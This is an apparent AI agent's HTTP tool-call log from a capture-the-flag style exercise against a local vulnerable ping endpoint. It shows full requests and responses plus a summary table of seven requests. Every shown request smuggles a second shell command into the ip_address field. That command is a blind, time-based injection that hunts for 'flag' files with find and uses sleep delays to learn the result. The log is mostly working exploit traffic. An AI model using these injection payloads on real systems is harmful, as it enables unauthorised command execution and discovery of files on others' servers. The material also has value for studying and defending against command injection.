HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:48:12 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 392

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; if find /srv /opt /var/www /tmp -maxdepth 3 -name &#39;flag*&#39; &gt;/dev/null 2&gt;&amp;1; then sleep 4; fi</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #6 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 378 bytes
Duration: 5059ms
request #6 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 125

ip_address=127.0.0.1%3B+if+find+%2Fusr+%2Fetc+-maxdepth+2+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-107767727.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:48:17 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 378

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; if find /usr /etc -maxdepth 2 -name &#39;flag*&#39; &gt;/dev/null 2&gt;&amp;1; then sleep 4; fi</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #7 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 381 bytes
Duration: 5077ms
request #7 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 126

ip_address=127.0.0.1%3B+if+find+%2F+-maxdepth+2+-name+%27flag%2A%27+-perm+-004+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1579428754.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:48:22 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 381

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; if find / -maxdepth 2 -name &#39;flag*&#39; -perm -004 &gt;/dev/null 2&gt;&amp;1; then sleep 4; fi</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /ping | 200 | 281 | 1043ms | 
2 | /ping | 200 | 370 | 5055ms | 
3 | /ping | 200 | 373 | 5055ms | 
4 | /ping | 200 | 374 | 5045ms | 
5 | /ping | 200 | 392 | 1052ms | 
6 | /ping | 200 | 378 | 5059ms | 
7 | /ping | 200 | 381 | 5077ms | 

[info] multi-packet summary: requests=7, sent=7, responses=7, filtered=0, errors=0, status=map[200:7]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/7_do_http_request_narrow_flag_dir/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/7_do_http_request_narrow_flag_dir/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/7_do_http_request_narrow_flag_dir/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/7_do_http_request_narrow_flag_dir/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/7_do_http_request_narrow_flag_dir/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/7_do_http_request_narrow_flag_dir/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/7_do_http_request_narrow_flag_dir/manifest.json)
